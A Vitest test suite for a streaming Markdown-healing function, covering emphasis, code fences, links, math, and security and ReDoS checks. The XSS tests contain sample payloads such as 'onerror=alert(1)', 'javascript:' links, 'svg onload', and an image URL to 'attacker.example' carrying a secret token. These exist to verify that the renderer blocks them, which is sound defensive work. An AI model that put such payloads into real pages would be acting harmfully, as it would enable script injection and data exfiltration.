import { describe, expect, test } from 'vitest';
import { completePartialMarkdown } from '../index';
import {
  tinyMarkdown,
  tinyMarkdownGfmSafe,
  htmlUnrestricted,
  mark,
  math,
  emphasis,
  strikethrough,
  inlineCode,
  emojis,
  attrs,
  footnotes,
  htmlEntitiesLite,
  referenceLinks,
} from '../../index';

describe('completePartialMarkdown()', () => {
  // -------- Inline code, emphasis, bold, and strikethrough healing --------

  test.each([
    // Label, Input, Expected
    ['empty string', '', ''],
    ['plain text', 'Hello world', 'Hello world'],
    ['unclosed single inline code', 'Run `npm install', 'Run `npm install`'],
    ['unclosed double inline code with inner single tick', 'Use ``code with `tick`', 'Use ``code with `tick` ``'],
    ['unclosed double inline code without trailing tick', 'Use ``code span', 'Use ``code span``'],
    ['closed inline code followed by unclosed inline code', '`a` and `b', '`a` and `b`'],
    ['unclosed inline code inside unclosed bold', '**bold `code', '**bold `code`**'],
    ['unclosed bold (**)', 'This is **important', 'This is **important**'],
    ['partial bold closer (**bold*)', 'This is **important*', 'This is **important**'],
    ['unclosed bold (__)', 'This is __important', 'This is __important__'],
    ['partial bold closer (__bold_)', 'This is __important_', 'This is __important__'],
    ['unclosed italic (*)', 'This is *emphasized', 'This is *emphasized*'],
    ['unclosed italic (_)', 'This is _emphasized', 'This is _emphasized_'],
    ['unclosed bold italic (***)', 'This is ***both', 'This is ***both***'],
    ['partial bold italic closer (***both*)', 'This is ***both*', 'This is ***both***'],
    ['partial bold italic closer (***both**)', 'This is ***both**', 'This is ***both***'],
    ['unclosed strikethrough (~~)', 'This is ~~old', 'This is ~~old~~'],
    ['partial strikethrough closer (~~old~)', 'This is ~~old~', 'This is ~~old~~'],
    ['nested bold then italic', 'This is **bold and *italic', 'This is **bold and *italic***'],
    ['nested italic then bold', 'This is *italic and **bold', 'This is *italic and **bold***'],
    ['nested bold with closed italic', 'This is **bold and *italic*', 'This is **bold and *italic***'],
    ['nested bold with intraword italic', '**a*b', '**a*b***'],
    ['nested strike then bold', '~~old and **bold', '~~old and **bold**~~'],
    ['nested bold then strike', '**bold and ~~old', '**bold and ~~old~~**'],
    ['triple opener with closed bold leaving italic', '***bold** and italic', '***bold** and italic*'],
    ['trailing space inside bold keeps right-flanking', 'Hello **bold ', 'Hello **bold** '],
    ['trailing newline inside italic keeps right-flanking', 'Hello *italic\n', 'Hello *italic*\n'],
    ['underscore italic with intraword underscore', '_italic_word', '_italic_word_'],
    // Default-path Bug 1: trailing unescaped `\` inside open emphasis/strikethrough
    ['trailing unescaped backslash inside bold', 'Hello **bold\\', 'Hello **bold**'],
    ['trailing unescaped backslash inside italic', 'Hello *italic\\', 'Hello *italic*'],
    ['trailing unescaped backslash inside underscore italic', 'Hello _italic\\', 'Hello _italic_'],
    ['trailing unescaped backslash inside strikethrough', 'Hello ~~strike\\', 'Hello ~~strike~~'],
    ['trailing escaped double backslash inside bold stays intact', 'Hello **bold\\\\', 'Hello **bold\\\\**'],
    ['trailing triple backslash strips only the unescaped 3rd backslash', 'Hello **bold\\\\\\', 'Hello **bold\\\\**'],
    ['trailing space before unescaped backslash inside bold', 'Hello **bold \\', 'Hello **bold** '],
    ['bare opener followed by only unescaped backslash drops opener', 'Hello **\\', 'Hello **'],
    // P1 branch coverage cases (mergeSkipSpans disjoint/nested, whitespace-only post-strip, mismatched closer)
    ['disjoint inline code and completed link in same trailing block', '`code` [link](https://example.com) **bold', '`code` [link](https://example.com) **bold**'],
    ['nested inline code inside completed link destination', '[a](https://example.com/`x`) **bold', '[a](https://example.com/`x`) **bold**'],
    ['mismatched closing delimiter leaves inner opener on stack', '**foo _bar**', '**foo _bar**_**'],
  ])('heals %s', (_label, input, expected) => {
    expect(completePartialMarkdown(input)).toBe(expected);
  });

  // -------- Non-mutation & false-positive guards --------

  test.each([
    ['already complete bold', 'Hello **world**'],
    ['already complete italic', 'Hello *world* and _friend_'],
    ['already complete bold italic', 'Hello ***world***'],
    ['already complete inline code', 'Run `npm test` now'],
    ['already complete strikethrough', 'Old ~~text~~ gone'],
    ['already complete link', 'Visit [Example](https://example.com)'],
    ['already complete link with balanced parens', 'See [Wiki](https://en.wikipedia.org/wiki/Foo_(bar))'],
    ['already complete image', 'Look ![Logo](https://example.com/logo.png)'],
    ['already complete reference image', 'Look ![Logo][logo]'],
    ['already complete reference link', 'Check [text][ref]'],
    ['already complete nested bold/italic', '**a*b*c**'],
    ['already complete shared closer ***', '**bold *italic***'],
    ['word-internal snake_case', 'Use my_snake_case_variable here'],
    ['word-internal double underscore', 'foo__bar stays untouched'],
    ['URL with leading underscore path segment', 'See https://example.com/_internal/path'],
    ['completed link URL containing * and _', 'See [docs](https://example.com/a*b_c) today'],
    ['unordered list marker (* )', '* Item 1\n* Item 2'],
    ['nested list marker', '  * Sub-item'],
    ['arithmetic multiplication', 'Result is 2 * 3 = 6'],
    ['math less-than comparison', 'Ensure x < 5 and a < b'],
    ['single tilde (not GFM strikethrough)', 'Approx ~100 items'],
    ['bare trailing ** opener with no content', 'Hello **'],
    ['bare trailing * opener with no content', 'Hello *'],
    ['bare trailing ~~ opener with no content', 'Hello ~~'],
    ['bare trailing backtick with no content', 'Run `'],
    ['horizontal rule ***', '***'],
    ['backslash-escaped emphasis', 'This is \\*not italic'],
    ['backslash-escaped inline code', 'This is \\`not code'],
    ['backslash-escaped HTML tag', 'This is \\<script'],
    ['backslash-escaped link bracket', 'This is \\[not link](https://example.com/pa'],
    ['GFM task list item', '- [ ] Write tests\n- [x] Ship'],
    ['footnote reference', 'Note[^1]'],
    ['closed inline code protecting HTML & links', 'Use `<script>` and `[a](b` safely'],
    ['unclosed inline code protecting HTML & emphasis', 'Use `<span> and **bold`'],
    ['trailing blank lines leave empty tail untouched', 'Para 1\n\n'],
    ['default mode leaves trailing backslash outside emphasis untouched', 'Hello \\'],
    ['default mode leaves bare < untouched', 'Hello <'],
    ['default mode leaves [text][ref untouched', 'Check [text][ref'],
    ['default mode leaves ==mark untouched', 'Hello ==mark'],
    ['default mode leaves $math untouched', 'Formula $E = mc'],
  ])('leaves %s untouched', (_label, input) => {
    expect(completePartialMarkdown(input)).toBe(input);
  });

  // -------- Trailing-block scoping & open fenced code blocks --------

  test.each([
    [
      'earlier paragraph with unmatched ** is never mutated',
      'Earlier **unmatched\n\nCurrent *italic',
      'Earlier **unmatched\n\nCurrent *italic*',
    ],
    [
      'CRLF blank line scoping preserves earlier paragraph',
      'First *open\r\n\r\nSecond **bold',
      'First *open\r\n\r\nSecond **bold**',
    ],
    [
      'whitespace-only blank line scopes to trailing block',
      'First ~~open\n   \nSecond `code',
      'First ~~open\n   \nSecond `code`',
    ],
    [
      'open backtick code fence is untouched',
      '```ts\nconst x = "**not bold";\nconst y = `<div',
      '```ts\nconst x = "**not bold";\nconst y = `<div',
    ],
    [
      'open tilde code fence is untouched',
      '~~~\n*not italic\n[link](https://ex',
      '~~~\n*not italic\n[link](https://ex',
    ],
    [
      'open 4-backtick fence not closed by 3-backtick line',
      '````md\n```\n**still inside fence',
      '````md\n```\n**still inside fence',
    ],
    [
      'open fence inside blockquote is untouched',
      '> ```js\n> const a = **bold',
      '> ```js\n> const a = **bold',
    ],
    [
      'closed code fence followed by unclosed bold heals trailing block',
      '```js\nconst a = 1;\n```\n\nNow **bold',
      '```js\nconst a = 1;\n```\n\nNow **bold**',
    ],
    [
      'backtick in info string does not open a fence (CommonMark §4.5)',
      '```a`b\n\nStill **bold',
      '```a`b\n\nStill **bold**',
    ],
  ])('handles block scoping: %s', (_label, input, expected) => {
    expect(completePartialMarkdown(input)).toBe(expected);
  });

  // -------- Incomplete links, images, and raw HTML neutralization --------

  test.each([
    ['incomplete link URL', 'Check [my link](https://example.com/pa', 'Check my link'],
    ['incomplete link right after (', 'Check [my link](', 'Check my link'],
    ['incomplete link with nested parens in URL', 'Check [wiki](https://en.wikipedia.org/wiki/Foo_(bar', 'Check wiki'],
    ['incomplete link with formatted label', 'Check [my **bold** link](https://example.com/pa', 'Check my **bold** link'],
    ['incomplete link with unclosed emphasis in label', 'Check [my **bold](https://example.com/pa', 'Check my **bold**'],
    ['incomplete link with inline code in label', 'Check [see `code`](https://example.com/pa', 'Check see `code`'],
    ['incomplete link after completed link', 'See [a](https://a.com) and [b](https://b.com/pa', 'See [a](https://a.com) and b'],
    ['incomplete link wrapping completed image', '[![alt](https://ex.com/a.png)](https://ex.com/pa', '![alt](https://ex.com/a.png)'],
    ['incomplete image URL', 'Look ![diagram](https://example.com/img.pn', 'Look '],
    ['incomplete image before ]', 'Look ![diagram', 'Look '],
    ['incomplete image right after ]', 'Look ![diagram]', 'Look '],
    // Default-path Bug 2: reference-style image tails
    ['incomplete reference-style image tail (![alt][ref)', 'Look ![alt][ref', 'Look '],
    ['incomplete reference-style image right after [ (![alt][)', 'Look ![alt][', 'Look '],
    ['incomplete reference-style image after completed one', 'Look ![a][1] and ![b][ref', 'Look ![a][1] and '],
    ['incomplete opening HTML tag', 'Hello <scr', 'Hello '],
    ['incomplete HTML tag with attribute', 'Hello <a href="https://ex', 'Hello '],
    ['incomplete closing HTML tag', 'Hello </div', 'Hello '],
    ['incomplete HTML comment', 'Hello <!-- draft', 'Hello '],
    ['incomplete link containing partial HTML tag', 'Check [click <scr](https://ex', 'Check click '],
    ['unclosed inline code protects partial link & HTML', 'Use `[a](https://ex <scr', 'Use `[a](https://ex <scr`'],
    // P1 branch coverage: whitespace-only post-strip tail
    ['whitespace-only tail after stripping HTML tag', '   <scr', '   '],
    ['whitespace-only tail after stripping image', '   ![alt', '   '],
  ])('neutralizes %s', (_label, input, expected) => {
    expect(completePartialMarkdown(input)).toBe(expected);
  });

  // -------- Opt-in stripTrailing: true --------

  describe('opt-in stripTrailing: true', () => {
    test.each([
      // Bare `<`
      ['bare < at EOF', 'Hello <', 'Hello '],
      ['escaped \\< stays untouched', 'Hello \\<', 'Hello \\<'],
      // Partial HTML entities
      ['partial named HTML entity (&amp)', 'Tom &amp', 'Tom '],
      ['partial decimal HTML entity (&#12)', 'Char &#12', 'Char '],
      ['partial hex HTML entity (&#x1f)', 'Char &#x1f', 'Char '],
      ['partial numeric entity opener (&#)', 'Char &#', 'Char '],
      ['partial hex entity opener (&#x)', 'Char &#x', 'Char '],
      ['completed HTML entity (&amp;) stays untouched', 'Tom &amp;', 'Tom &amp;'],
      ['bare & stays untouched', 'Tom &', 'Tom &'],
      ['invalid numeric entity (&123) stays untouched', 'Code &123', 'Code &123'],
      ['escaped \\&amp stays untouched', 'Tom \\&amp', 'Tom \\&amp'],
      // Partial emoji shortcodes
      ['partial emoji shortcode (:smi)', 'Hello :smi', 'Hello '],
      ['partial emoji shortcode (:+1)', 'Nice :+1', 'Nice '],
      ['partial emoji shortcode at start of block', ':smi', ''],
      ['completed emoji (:smile:) stays untouched', 'Hello :smile:', 'Hello :smile:'],
      ['time literal (10:30) stays untouched', 'Meet at 10:30', 'Meet at 10:30'],
      ['URL scheme (https://) stays untouched', 'Visit https://', 'Visit https://'],
      ['label with colon (Note:) stays untouched', 'Note:', 'Note:'],
      ['word:word stays untouched', 'foo:bar', 'foo:bar'],
      // Partial attribute blocks
      ['partial class attribute block ({.clas)', '# Title {.clas', '# Title '],
      ['partial id attribute block ({#my-id)', '**bold**{#my-id', '**bold**'],
      ['completed attribute block ({.cls}) stays untouched', '# Title {.cls}', '# Title {.cls}'],
      ['non-attribute brace ({foo) stays untouched', 'Object {foo', 'Object {foo'],
      ['escaped \\{.clas stays untouched', '# Title \\{.clas', '# Title \\{.clas'],
      // Partial footnote refs
      ['partial footnote ref ([^1)', 'Note[^1', 'Note'],
      ['partial footnote ref opener ([^)', 'Note[^', 'Note'],
      ['completed footnote ref ([^1]) stays untouched', 'Note[^1]', 'Note[^1]'],
      ['escaped \\[^1 stays untouched', 'Note\\[^1', 'Note\\[^1'],
      // Trailing backslash
      ['trailing unescaped backslash', 'Hello \\', 'Hello '],
      ['trailing escaped double backslash stays untouched', 'Hello \\\\', 'Hello \\\\'],
      ['trailing triple backslash strips only the 3rd', 'Hello \\\\\\', 'Hello \\\\'],
      // Bare empty inline openers
      ['bare trailing *', 'Hello *', 'Hello '],
      ['bare trailing **', 'Hello **', 'Hello '],
      ['bare trailing ***', 'Hello ***', 'Hello '],
      ['bare trailing _', 'Hello _', 'Hello '],
      ['bare trailing __', 'Hello __', 'Hello '],
      ['bare trailing ~~', 'Hello ~~', 'Hello '],
      ['bare trailing ==', 'Hello ==', 'Hello '],
      ['bare trailing single backtick', 'Run `', 'Run '],
      ['bare trailing double backtick', 'Run ``', 'Run '],
      ['bare trailing opener after open bold', 'Hello **bold *', 'Hello **bold** '],
      ['closed bold at EOF is NOT stripped', 'Hello **bold**', 'Hello **bold**'],
      ['list marker (* ) is NOT stripped', '* ', '* '],
      ['single ~ is NOT stripped', 'Approx ~', 'Approx ~'],
      ['single = is NOT stripped', 'x =', 'x ='],
      // Unclosed reference-style link tails
      ['unclosed reference link ([text][ref)', 'Check [text][ref', 'Check text'],
      ['unclosed reference link right after [ ([text][)', 'Check [text][', 'Check text'],
      ['unclosed reference link with bold label', 'Check [my **bold**][ref', 'Check my **bold**'],
      ['unclosed reference link with unclosed bold in label', 'Check [my **bold][ref', 'Check my **bold**'],
      ['completed reference link ([text][ref]) stays untouched', 'Check [text][ref]', 'Check [text][ref]'],
      // Open fenced code block partial closing fence line
      ['partial closing backtick fence line (2 ticks)', '```ts\nconst x = 1\n``', '```ts\nconst x = 1'],
      ['partial closing backtick fence line (1 tick)', '```ts\nconst x = 1\n`', '```ts\nconst x = 1'],
      ['partial closing tilde fence line (2 tildes)', '~~~\ncode\n~~', '~~~\ncode'],
      ['partial closing 4-backtick fence line (3 ticks)', '````md\ncode\n```', '````md\ncode'],
      ['partial closing fence line with CRLF', '```ts\r\nconst x = 1\r\n``', '```ts\r\nconst x = 1'],
      ['partial closing fence line inside blockquote', '> ```js\n> const a = 1\n> ``', '> ```js\n> const a = 1'],
      ['mismatched partial closer inside backtick fence is NOT stripped', '```ts\nconst x = 1\n~~', '```ts\nconst x = 1\n~~'],
      ['non-fence content inside open fence is NOT stripped', '```ts\nconst x = "<div &amp :smi"', '```ts\nconst x = "<div &amp :smi"'],
      ['opening fence alone on single line is NOT stripped', '```ts', '```ts'],
      ['partial fence chars followed by code on last line is NOT stripped', '```ts\nconst x = 1\n``foo', '```ts\nconst x = 1\n``foo'],
      // Protected spans
      ['inline code protects trailing tokens', 'Use `&amp :smi {.clas`', 'Use `&amp :smi {.clas`'],
      ['trailing token after closed inline code IS stripped', 'Use `code` &amp', 'Use `code` '],
      ['trailing token inside open bold strips then closes bold', 'Hello **bold &amp', 'Hello **bold** '],
    ])('handles %s', (_label, input, expected) => {
      expect(completePartialMarkdown(input, { stripTrailing: true })).toBe(expected);
    });
  });

  // -------- Opt-in mark: true --------

  describe('opt-in mark: true', () => {
    test.each([
      ['unclosed mark (==text)', 'This is ==highlighted', 'This is ==highlighted=='],
      ['partial mark closer (==text=)', 'This is ==highlighted=', 'This is ==highlighted=='],
      ['trailing backslash inside mark', 'This is ==highlighted\\', 'This is ==highlighted=='],
      ['nested bold and mark', 'This is **bold ==mark', 'This is **bold ==mark==**'],
      ['trailing space inside mark keeps right-flanking', 'This is ==mark ', 'This is ==mark== '],
      ['already complete mark stays untouched', 'This is ==mark==', 'This is ==mark=='],
      ['space-padded == text stays untouched', 'x == y', 'x == y'],
      ['triple === stays untouched', '===', '==='],
      ['single = stays untouched', 'a = b', 'a = b'],
    ])('handles %s', (_label, input, expected) => {
      expect(completePartialMarkdown(input, { mark: true })).toBe(expected);
    });

    test('renders healed ==mark cleanly with mark plugin', () => {
      const md = tinyMarkdown(emphasis, mark);
      expect(md.render(completePartialMarkdown('Hello ==world', { mark: true }))).toBe(
        '<p>Hello <mark>world</mark></p>'
      );
      expect(md.render(completePartialMarkdown('Hello ==world=', { mark: true }))).toBe(
        '<p>Hello <mark>world</mark></p>'
      );
    });
  });

  // -------- Opt-in math: true --------

  describe('opt-in math: true', () => {
    test.each([
      ['unclosed multi-line display math', '$$\nE = mc^2', '$$\nE = mc^2\n$$'],
      ['unclosed multi-line display math with trailing newline', '$$\nE = mc^2\n', '$$\nE = mc^2\n$$'],
      ['partial closer on multi-line display math (\\n$)', '$$\nE = mc^2\n$', '$$\nE = mc^2\n$$'],
      ['unclosed single-line display math', '$$E = mc^2', '$$E = mc^2$$'],
      ['partial closer on single-line display math ($)', '$$E = mc^2$', '$$E = mc^2$$'],
      ['already complete display math stays untouched', '$$\nE = mc^2\n$$', '$$\nE = mc^2\n$$'],
      ['bare $$ with no body stays untouched', '$$', '$$'],
      ['bare $$\\n with no body stays untouched', '$$\n', '$$\n'],
      ['unclosed inline math ($E = mc)', 'Formula $E = mc', 'Formula $E = mc$'],
      ['unclosed inline math protects * from emphasis healing', 'Formula $a + *b', 'Formula $a + *b$'],
      ['unclosed inline math protects _ from emphasis healing', 'Formula $x_1 + _y', 'Formula $x_1 + _y$'],
      ['unclosed inline math protects < from HTML stripping', 'Formula $x < y', 'Formula $x < y$'],
      ['unclosed inline math with trailing space keeps Pandoc closing rule', 'Formula $a + b ', 'Formula $a + b$ '],
      ['unclosed inline math with trailing unescaped backslash', 'Formula $a \\', 'Formula $a$ '],
      ['closed inline math protects inner * and _', 'See $a * b_1$ and **bold', 'See $a * b_1$ and **bold**'],
      ['bare $ at EOF stays untouched', 'Price $', 'Price $'],
      ['$ followed by space stays untouched (currency/prose)', 'Price $ 50', 'Price $ 50'],
      ['escaped \\$ stays untouched', 'Cost \\$50 and **bold', 'Cost \\$50 and **bold**'],
      ['inline code protects $ from math healing', 'Run `$HOME` now', 'Run `$HOME` now'],
      ['completed single-line display math followed by bold', '$$E = mc^2$$\nNow **bold', '$$E = mc^2$$\nNow **bold**'],
      ['inline $$ run is skipped without opening single-dollar math', 'Price $$ and **bold', 'Price $$ and **bold**'],
      ['escaped \\$ inside closed inline math', 'Formula $a + \\$5$ and **bold', 'Formula $a + \\$5$ and **bold**'],
      ['adjacent code span and closed math span protect * from emphasis', '`a`$b *c$', '`a`$b *c$'],
      ['adjacent code span and closed math span protect < from HTML strip', '`a`$x <y$', '`a`$x <y$'],
      ['adjacent code span and unclosed math span protect <scr from HTML strip', '`a`$x <scr', '`a`$x <scr$'],
      ['closed multi-line inline code span protects inner $$ line', '`foo\n$$\nbar`', '`foo\n$$\nbar`'],
    ])('handles %s', (_label, input, expected) => {
      expect(completePartialMarkdown(input, { math: true })).toBe(expected);
    });

    test('renders healed math cleanly with math plugin without emphasis leak', () => {
      const md = tinyMarkdown(inlineCode, math(), emphasis);
      expect(md.render(completePartialMarkdown('Formula $a + *b', { math: true }))).toBe(
        '<p>Formula <span class="math math-inline">a + *b</span></p>'
      );
      expect(md.render(completePartialMarkdown('$$\nE = mc^2', { math: true }))).toBe(
        '<div class="math math-display">E = mc^2</div>'
      );
      expect(md.render(completePartialMarkdown('$$\nE = mc^2\n$', { math: true }))).toBe(
        '<div class="math math-display">E = mc^2</div>'
      );
    });
  });

  // -------- Option flags --------

  test('respects individual option flags', () => {
    expect(completePartialMarkdown('Run `npm', { inlineCode: false })).toBe('Run `npm');
    expect(completePartialMarkdown('Use `<span>', { inlineCode: false })).toBe('Use `<span>');
    expect(completePartialMarkdown('Hello **bold', { emphasis: false })).toBe('Hello **bold');
    expect(completePartialMarkdown('Hello ~~old', { strikethrough: false })).toBe('Hello ~~old');
    expect(completePartialMarkdown('See [a](https://ex', { links: false })).toBe('See [a](https://ex');
    expect(completePartialMarkdown('Look ![a](https://ex', { links: false })).toBe('Look ![a](https://ex');
    expect(completePartialMarkdown('Look ![a][ref', { links: false })).toBe('Look ![a][ref');
    expect(completePartialMarkdown('Hello <scr', { incompleteHtml: false })).toBe('Hello <scr');
    expect(completePartialMarkdown('Hello **bold ~~old', { emphasis: false, strikethrough: false })).toBe('Hello **bold ~~old');
    expect(completePartialMarkdown('Hello ==mark', { mark: false })).toBe('Hello ==mark');
    expect(completePartialMarkdown('Formula $E = mc', { math: false })).toBe('Formula $E = mc');
  });

  // -------- Rendered integration & Security / XSS invariants --------

  describe('Security & XSS invariants with TinyMarkdown renderers', () => {
    test('character-by-character streaming of javascript: link NEVER emits <a> or relative href="java"', () => {
      const payload = 'Click [here](javascript:alert(1)) now';
      for (let len = 1; len <= payload.length; len++) {
        const prefix = payload.slice(0, len);
        const healed = completePartialMarkdown(prefix);
        const html = tinyMarkdownGfmSafe.render(healed);

        expect(html).not.toContain('<a ');
        expect(html).not.toContain('href=');
        expect(html).not.toContain('javascript:');
      }
    });

    test('character-by-character streaming of https link NEVER leaks partial autolink URLs', () => {
      const payload = 'Check [my link](https://example.com/path/to/page)';
      for (let len = 1; len < payload.length; len++) {
        const prefix = payload.slice(0, len);
        const healed = completePartialMarkdown(prefix);
        const html = tinyMarkdownGfmSafe.render(healed);

        expect(html).not.toContain('<a ');
        expect(html).not.toContain('https://example.com');
      }
      // Final complete frame renders the real link
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown(payload))).toBe(
        '<p>Check <a href="https://example.com/path/to/page">my link</a></p>'
      );
    });

    test('character-by-character streaming of image NEVER emits premature <img> or partial URL <a>', () => {
      const payload = 'Look ![chart](https://attacker.example/leak?secret=token123)';
      for (let len = 1; len < payload.length; len++) {
        const prefix = payload.slice(0, len);
        const healed = completePartialMarkdown(prefix);
        const html = tinyMarkdownGfmSafe.render(healed);

        expect(html).not.toContain('<img');
        expect(html).not.toContain('<a ');
        expect(html).not.toContain('attacker.example');
      }
      // Final complete frame renders the real image
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown(payload))).toContain('<img ');
    });

    test('character-by-character streaming with stripTrailing: true has zero XSS regressions across full stack', () => {
      const fullMd = tinyMarkdown(
        inlineCode,
        emphasis,
        strikethrough,
        mark,
        math(),
        htmlEntitiesLite,
        emojis,
        attrs(),
        footnotes,
        referenceLinks
      );
      const payloads = [
        'Hello **bold** &amp; :smile: {.cls} Note[^1] <img src=x onerror=alert(1)>',
        'Click [safe][ref] and ![pic][img] ==hi==',
        'Formula $x < y$ and **bold\\**',
      ];

      for (const payload of payloads) {
        for (let len = 1; len <= payload.length; len++) {
          const prefix = payload.slice(0, len);
          const healed = completePartialMarkdown(prefix, {
            stripTrailing: true,
            mark: true,
            math: true,
          });
          const html = fullMd.render(healed);

          expect(html).not.toContain('<script');
          expect(html).not.toContain('<img');
          expect(html).not.toMatch(/<[a-z][^>]*\bonerror=/i);
          expect(html).not.toContain('\u001A');
        }
      }
    });

    test('partial raw HTML tags are NEVER auto-closed even under htmlUnrestricted or htmlWhitelist', () => {
      const unrestricted = tinyMarkdown(htmlUnrestricted);
      const payloads = [
        'Hello <script>alert(1)</script',
        'Hello <script',
        'Hello <img src=x onerror=alert(1)',
        'Hello <a href="&#106;avascript:alert(1)',
        'Hello <svg onload=alert(1)',
      ];

      for (const payload of payloads) {
        const healedDefault = completePartialMarkdown(payload);
        const healedNoStrip = completePartialMarkdown(payload, { incompleteHtml: false });

        // Must never append `>` to close an unclosed tag
        expect(healedDefault.endsWith('>')).toBe(false);
        expect(healedNoStrip.endsWith('>')).toBe(false);

        const safeHtml = tinyMarkdownGfmSafe.render(healedDefault);
        expect(safeHtml).not.toContain('<script');
        expect(safeHtml).not.toContain('onerror');
        expect(safeHtml).not.toContain('onload');
        expect(safeHtml).not.toContain('javascript:');

        // Even with htmlUnrestricted, a partial `<img src=x onerror=alert(1)` must not be closed into a live tag
        if (!payload.includes('>')) {
          expect(unrestricted.render(healedDefault)).not.toContain('<script');
          expect(unrestricted.render(healedDefault)).not.toContain('<img');
          expect(unrestricted.render(healedDefault)).not.toContain('<svg');
        }
      }
    });

    test('SEC-02 sentinel safety: literal \\u001A characters never forge or leak stashed HTML', () => {
      const input = 'Hello \u001A0\u001A **bold and `code';
      const healed = completePartialMarkdown(input);
      expect(healed).not.toContain('\u001A1\u001A');

      const html = tinyMarkdownGfmSafe.render(healed);
      expect(html).not.toContain('\u001A');
      expect(html).toBe('<p>Hello 0 <strong>bold and <code>code</code></strong></p>');
    });

    test('rendered HTML for healed **bold*, **bold , and **bold\\ avoids italic/raw flicker', () => {
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown('This is **bold*'))).toBe(
        '<p>This is <strong>bold</strong></p>'
      );
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown('This is **bold '))).toBe(
        '<p>This is <strong>bold</strong></p>'
      );
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown('This is **bold\\'))).toBe(
        '<p>This is <strong>bold</strong></p>'
      );
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown('This is *italic\\'))).toBe(
        '<p>This is <em>italic</em></p>'
      );
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown('This is ~~strike\\'))).toBe(
        '<p>This is <del>strike</del></p>'
      );
    });
  });

  // -------- ReDoS & Algorithmic DoS timing bounds --------

  describe('ReDoS and linear O(N) performance', () => {
    const MAX_MS = 500;

    test.each([
      ['10k unclosed **', '**a '.repeat(5_000), {}],
      ['10k unclosed single backticks', '` '.repeat(10_000), {}],
      ['10k varying backtick runs', Array.from({ length: 100 }, (_, i) => '`'.repeat((i % 7) + 1) + 'x').join(' '), {}],
      ['10k unclosed [a]( links', '[a]('.repeat(5_000), {}],
      ['10k nested [ brackets', '['.repeat(10_000) + 'a', {}],
      ['10k unclosed < tags', '<a '.repeat(5_000), {}],
      ['20k blank lines + trailing bold', '\n'.repeat(20_000) + '**bold', {}],
      ['10k underscores in snake_case', 'a_'.repeat(10_000) + 'z', {}],
      ['10k lines inside open fence', '```ts\n' + 'const x = "**a";\n'.repeat(5_000), {}],
      ['10k {. repeats closed by } under stripTrailing', '{.'.repeat(5_000) + '}', { stripTrailing: true }],
      ['10k [^ repeats closed by ] under stripTrailing', '[^'.repeat(5_000) + ']', { stripTrailing: true }],
      ['10k &a repeats closed by ; under stripTrailing', '&a'.repeat(5_000) + ';', { stripTrailing: true }],
      ['10k :a repeats under stripTrailing', ' :a'.repeat(5_000), { stripTrailing: true }],
      ['10k $1 currency runs under math', '$1 '.repeat(5_000), { math: true }],
      ['10k $a runs under math', '$a '.repeat(5_000), { math: true }],
      ['10k == runs under mark', '==a '.repeat(5_000), { mark: true }],
    ])('completes %s within linear time budget (< 500ms)', (_label, payload, opts) => {
      const start = performance.now();
      const out = completePartialMarkdown(payload, opts);
      const elapsed = performance.now() - start;

      expect(typeof out).toBe('string');
      expect(elapsed).toBeLessThan(MAX_MS);
    });
  });
});
